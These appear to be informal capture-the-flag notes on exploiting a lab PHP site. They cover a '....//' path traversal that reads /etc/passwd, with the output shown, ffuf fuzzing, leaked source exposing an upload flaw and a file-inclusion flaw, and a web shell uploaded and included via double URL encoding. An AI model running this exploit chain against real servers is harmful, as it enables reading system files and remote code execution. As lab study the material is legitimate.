curl 'http://154.57.164.72:36291/api/image.php?p=....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd'
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
messagebus:x:100:101::/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:997:997:systemd Time Synchronization:/:/usr/sbin/nologin

```
....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//....//etc/passwd
```
This payload works 
so now i will try to apply php filter but for that first I will fuzz for php files so i know what to read.
```
ffuf -w /usr/share/dirbuster/wordlists/directory-list-2.3-small.txt -u http://154.57.164.72:35984/FUZZ.php
```
It gave me 
index
apply
thanks

```
?p=....//contact.php
```

```
<?php
                    $region = "AT";
                    $danger = false;

                    if (isset($_GET["region"])) {
                        if (str_contains($_GET["region"], ".") || str_contains($_GET["region"], "/")) {
                            echo "'region' parameter contains invalid character(s)";
                            $danger = true;
                        } else {
                            $region = urldecode($_GET["region"]);
                        }
                    }

                    if (!$danger) {
                        include "./regions/" . $region . ".php";
                    }
                    ?>
                </p>

```
This shows that / are blocked so 
I will try to read image.php
```
p?=....//api//image.php
```

```
<?php
if (isset($_GET["p"])) {
    $path = "../images/" . str_replace("../", "", $_GET["p"]);
    $contents = file_get_contents($path);
    header("Content-Type: image/jpeg");
    echo $contents;
}

```

I also saw application.php in apply tab so I will try to read that aswell
```
<?php
$firstName = $_POST["firstName"];
$lastName = $_POST["lastName"];
$email = $_POST["email"];
$notes = (isset($_POST["notes"])) ? $_POST["notes"] : null;

$tmp_name = $_FILES["file"]["tmp_name"];
$file_name = $_FILES["file"]["name"];
$ext = end((explode(".", $file_name)));
$target_file = "../uploads/" . md5_file($tmp_name) . "." . $ext;
move_uploaded_file($tmp_name, $target_file);

header("Location: /thanks.php?n=" . urlencode($firstName));

```
Interesting 

Now I know where my uploaded file is going that is ../uploads/md5hashnamed

so i uploaded shell.php with shell in it and then I accessed it thru 
```
contact.php?region=../uploads/shell.php
```

region=shell.php 
isme shell.php ka md5sum ayega it will be done thru cmd where we will use md5sum shell.php
then we will double url encode ..uploads/shell.php
then ez
